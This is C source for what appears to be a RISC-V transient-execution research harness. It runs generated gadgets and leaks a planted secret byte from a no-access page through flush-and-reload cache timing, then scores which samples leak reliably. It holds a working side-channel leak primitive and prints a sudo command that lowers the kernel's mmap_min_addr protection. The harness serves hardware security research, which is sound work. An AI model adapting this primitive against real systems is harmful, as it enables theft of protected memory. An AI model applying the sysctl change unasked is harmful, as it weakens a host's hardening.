#define _GNU_SOURCE

#include <stdbool.h>
#include <limits.h>
#include <stdint.h>
#include <math.h>
#include <stdio.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sched.h>
#include <string.h>
#include <signal.h>
#include <assert.h>
#include <unistd.h>
#include <stdlib.h>

#include "_generated_sample_metadata.h"

#define PAGE_SIZE 4096

#define MAX_ATTEMPTS 10
#define NUM_CACHE_HITS_THRESHOLD 8
#define REQUIRED_LEAKS 5

// In cycles
#define CACHE_HIT_THRESHOLD 1390

struct child_args {
    void *trampoline;
    char *secret;
};

extern void main_trampoline();
extern void child_signal_handler(int signo);

void *const user_vma = (void *)0x4000;
void *const supervisor_vma = (void *)0x5000;
void (*const gadget)() = (void *)0x6000;

#define STRIDE_LEN 64
#define FLUSH_ARR_ENTRIES 40000

char *flush_arr;
char *oracle_arr;

#define CHILD_STACK_SIZE (PAGE_SIZE * 8)
void *child_stack;

// python: random.shuffle(range(256))
// Used for 2 things:
// - Defeating the prefetcher when probing the oracle array
// - Testing values to leak in a random order
int shuffle_256[] = {
    57,  72,  36,  26,  182, 139, 170, 245, 181, 100, 132, 104, 129, 161,
    61,  220, 246, 247, 86,  120, 123, 197, 160, 70,  80,  105, 154, 45,
    234, 144, 119, 35,  11,  98,  94,  133, 216, 12,  173, 235, 175, 156,
    81,  101, 128, 177, 54,  69,  136, 3,   229, 186, 84,  233, 66,  138,
    63,  178, 189, 82,  91,  9,   32,  102, 115, 146, 141, 195, 252, 191,
    236, 121, 46,  56,  51,  103, 230, 22,  0,   31,  166, 185, 206, 153,
    228, 17,  169, 90,  162, 241, 92,  24,  217, 143, 215, 60,  207, 205,
    149, 244, 114, 183, 95,  214, 59,  240, 226, 27,  249, 211, 224, 25,
    137, 255, 152, 117, 8,   172, 188, 113, 208, 200, 168, 67,  239, 127,
    158, 131, 116, 6,   85,  112, 248, 48,  58,  151, 174, 180, 71,  53,
    64,  196, 55,  242, 130, 99,  213, 77,  10,  163, 164, 14,  7,   97,
    134, 165, 89,  148, 223, 237, 210, 40,  19,  157, 187, 192, 209, 254,
    171, 145, 167, 135, 250, 238, 193, 184, 1,   108, 43,  125, 37,  218,
    29,  73,  93,  106, 201, 150, 179, 62,  122, 23,  190, 88,  34,  5,
    78,  21,  204, 225, 2,   251, 202, 147, 222, 28,  47,  96,  232, 87,
    18,  142, 176, 159, 124, 219, 16,  42,  79,  38,  15,  65,  221, 140,
    107, 33,  75,  111, 203, 199, 49,  39,  212, 126, 76,  243, 74,  68,
    253, 110, 30,  50,  231, 4,   41,  118, 198, 227, 109, 13,  155, 52,
    194, 20,  83,  44};


// Get cycle counter -- RISC-V equivalent of rdtsc
size_t rdcycle()
{
    size_t ret;
    asm volatile (
        "csrr %0, cycle"
        : "=r"(ret)
        :
    );

    return ret;
}

void fault_range(void *start, size_t npages)
{
    for (int i = 0; i < npages; i++)
        *((volatile char *)start + (i * STRIDE_LEN));
}

int child_invoke_gadget(void *arg)
{
    struct child_args *args = arg;
    assert(signal(SIGILL, child_signal_handler) != SIG_ERR);
    assert(signal(SIGSEGV, child_signal_handler) != SIG_ERR);
    assert(signal(SIGBUS, child_signal_handler) != SIG_ERR);
    fault_range(flush_arr, FLUSH_ARR_ENTRIES);

    // We must ensure the secret is in the cache, otherwise
    // the gadget will run too slowly and won't perform
    // the secret-dependent cacheline load
    *((volatile char *)args->secret);

    ((void (*)())main_trampoline)(args->trampoline);

    // Unreachable
}

void probe_oracle_arr(int *votes)
{
    char candidate = 0;
    int lowest = INT_MAX;
    for (size_t i = 0; i < 256; i++) {
        size_t index = shuffle_256[i];

        volatile char *target = (((volatile char *)oracle_arr) + (STRIDE_LEN * index));
        size_t start = rdcycle();
        asm volatile("fence.i");
        asm volatile("fence");

        *target;

        asm volatile("fence.i");
        asm volatile("fence");
        int time = rdcycle() - start;
        if (time < CACHE_HIT_THRESHOLD)
            votes[index]++;
    }
}

void call_gadget(void *trampoline, char *secret_addr, useconds_t delay, int *votes)
{
    // Ensure oracle array is backed by real pages
    fault_range(oracle_arr, 256);

    // Flush the entire cache / TLB
    fault_range(flush_arr, FLUSH_ARR_ENTRIES);

    struct child_args child_args;
    child_args.trampoline = trampoline;
    child_args.secret = secret_addr;

    pid_t child_tid =
        clone(child_invoke_gadget, child_stack + CHILD_STACK_SIZE, CLONE_VM, &child_args);
    assert(child_tid > 0);
    usleep(delay);

    probe_oracle_arr(votes);
    kill(child_tid, SIGKILL);

    int wstatus;
    assert(waitpid(child_tid, &wstatus, __WCLONE) != -1);
}

void check_mmap_min()
{
#define MMAP_MIN_PROC_FILE "/proc/sys/vm/mmap_min_addr"
#define MMAP_MIN_VAL 0x1000

    int fd = open(MMAP_MIN_PROC_FILE, O_RDONLY);
    if (fd == -1) {
        fprintf(stderr, "Could not open %s: %s\n", MMAP_MIN_PROC_FILE, strerror(errno));
        exit(1);
    }

    char buf[256];
    ssize_t sz = read(fd, buf, sizeof(buf));
    if (sz == -1) {
        fprintf(stderr, "Could not read from %s: %s\n", MMAP_MIN_PROC_FILE, strerror(errno));
        exit(1);
    }
    buf[sz] = '\0';
    close(fd);

    size_t min_addr = strtol(buf, NULL, 10);
    if (min_addr > MMAP_MIN_VAL) {
        fprintf(stderr, "mmap_min_addr value is too high (currently: 0x%x, needs to be 0x%x or less)\n", min_addr, MMAP_MIN_VAL);
        fprintf(stderr, "please run the following command to fix:\n", min_addr);
        fprintf(stderr, "echo 0x%x | sudo tee %s\n", MMAP_MIN_VAL, MMAP_MIN_PROC_FILE);
        exit(1);
    }
}

void unprotect_vmas()
{
    assert(mprotect(user_vma, PAGE_SIZE, PROT_READ | PROT_WRITE) == 0);
    assert(mprotect(supervisor_vma, PAGE_SIZE, PROT_READ | PROT_WRITE) == 0);
    assert(mprotect(gadget, PAGE_SIZE, PROT_READ | PROT_WRITE) == 0);
}

void protect_vmas()
{
    assert(mprotect(user_vma, PAGE_SIZE, PROT_READ | PROT_WRITE) == 0);
    assert(mprotect(supervisor_vma, PAGE_SIZE, PROT_NONE) == 0);
    assert(mprotect(gadget, PAGE_SIZE, PROT_READ | PROT_EXEC) == 0);
}

void reset_gadget_vmas(int sample_i, int variant_i)
{
    unprotect_vmas();

    memset(user_vma, 0x12, PAGE_SIZE);
    memset(supervisor_vma, 0xAB, PAGE_SIZE);

    size_t gadget_len = (uintptr_t)_gadget_end[sample_i][variant_i] - (uintptr_t)_gadget_start[sample_i][variant_i];
    memcpy(gadget, _gadget_start[sample_i][variant_i], gadget_len);

    protect_vmas();
}

void map_vmas()
{
    const int flags = MAP_ANONYMOUS | MAP_SHARED;
    const int prot = PROT_READ | PROT_WRITE;

    child_stack = mmap(NULL, CHILD_STACK_SIZE, prot, flags, 0, 0);
    assert(child_stack != MAP_FAILED);

    oracle_arr = mmap(NULL, STRIDE_LEN * 256, prot, flags, 0, 0);
    assert(oracle_arr != MAP_FAILED);

    flush_arr = mmap(NULL, STRIDE_LEN * FLUSH_ARR_ENTRIES, prot, flags, 0, 0);
    assert(flush_arr != MAP_FAILED);

    void *ret = mmap(user_vma, PAGE_SIZE, prot, flags | MAP_FIXED, 0, 0);
    assert(ret != MAP_FAILED);

    ret = mmap(supervisor_vma, PAGE_SIZE, prot, flags | MAP_FIXED, 0, 0);
    assert(ret != MAP_FAILED);

    ret = mmap(gadget, PAGE_SIZE, prot, flags | MAP_FIXED, 0, 0);
    assert(ret != MAP_FAILED);
}

void pin_to_core()
{
    cpu_set_t cpu_set;
    CPU_ZERO(&cpu_set);
    CPU_SET(0, &cpu_set);
    assert(sched_setaffinity(0, sizeof(cpu_set_t), &cpu_set) == 0);
}

void do_measure(int *votes, int sample_i, int variant_i, char secret_val)
{
    for (useconds_t delay = 0; delay < 10000; delay += 1000) {
        reset_gadget_vmas(sample_i, variant_i);

        unprotect_vmas();
        *((char *)_tl_addrs[sample_i]) = secret_val;
        protect_vmas();

        call_gadget(_sample_trampolines[sample_i], _tl_addrs[sample_i], delay, votes);
    }
}

char classify(int *votes, int *votes_0)
{
    int max = INT_MIN;
    char guess = 0;
    for (int i = 0; i < 256; i++) {
        if (votes_0[i] > 0)
            continue;

        if (votes[i] > max) {
            guess = i;
            max = votes[i];
        }
    }

    return guess;
}

double fact(int n) {
    double acc = 1;
    for (int v = 1; v < n + 1; v++)
        acc *= v;
    return acc;
}

double ncr(int n, int r) {
    return fact(n) / (fact(r) * fact(n - r));
}

double odds(int runs, int x, int allowable_set_sz)
{
    double acc = 0.0;
    double p = 1.0 / (double)allowable_set_sz;

    for (int k = x; k < runs + 1; k++)
        acc += ncr(runs, k) * pow(p, (double)k) * pow(1.0-p, (double)(runs - k));

    return acc;
}

int get_required_guesses(int runs, int allowable_set_sz)
{
    for (int x = 1; x < runs; x++) {
        if (odds(runs, x, allowable_set_sz) < 0.01)
            return x;
    }

    fprintf(stderr, "could not calculate required guesses for %d runs and %d allowable set sz",
                runs, allowable_set_sz);
    abort();
}

bool test_sample_variant(int sample_i, int variant_i)
{
    int votes[256], votes_0[256];
    memset(votes_0, 0, sizeof(votes));

    // Measure with 0 at the transient load address as a baseline
    do_measure(votes_0, sample_i, variant_i, '\0');

    // Determine how many successful guesses we need given this
    // allowable set size
    int allowable_set_sz = 256;
    for (int i = 0; i < 256; i++) {
        if (votes_0[i] != 0)
            allowable_set_sz--;
    }
    printf("    [ALLOWABLE_SET_SZ] %d\n", allowable_set_sz);

    int attempts = 0;
    int successes = 0;

#define ATTEMPTS 32
    int required_successes = get_required_guesses(ATTEMPTS, allowable_set_sz);
    for (int i = 0; i < 256; i++) {
        char val = shuffle_256[i];
        if (votes_0[val] > 0)
            continue;

        memset(votes, 0, sizeof(votes));
        do_measure(votes, sample_i, variant_i, val);

        char guess = classify(votes, votes_0);
        if (guess == val)
            successes++;

        attempts++;

        printf("    [VAL] 0x%x: [GUESS]: 0x%x [HITS]: %d (%d/%d correct, %d required)\n", val, guess, votes[val], successes, attempts, required_successes);
        if (successes >= required_successes || attempts >= ATTEMPTS)
            break;
    }

    return successes >= required_successes;
}

bool test_sample(int sample_i)
{
    for (int v = 0; v < N_VARIANTS; v++) {
        printf("[VARIANT] %s\n", _variant_names[v]);
        if (test_sample_variant(sample_i, v))
            return true;
    }

    return false;
}

int main() {
    // Unbuffer stdout for nicer logging when we pipe to tee
    setvbuf(stdout, NULL, _IONBF, 0);

    check_mmap_min();
    pin_to_core();
    map_vmas();

    int successes = 0;
    for (int i = 0; i < N_SAMPLES; i++) {
        printf("[TEST] %s (secret addr: %p)\n", _sample_names[i], _tl_addrs[i]);
        if (test_sample(i)) {
            successes++;
            printf("[PASS] %s\n", _sample_names[i]);
        } else {
            printf("[FAIL] %s\n", _sample_names[i]);
        }
    }

    printf("%d/%d verified (%.0f pct success rate)\n", successes, N_SAMPLES, ((float)successes/N_SAMPLES) * 100);
}
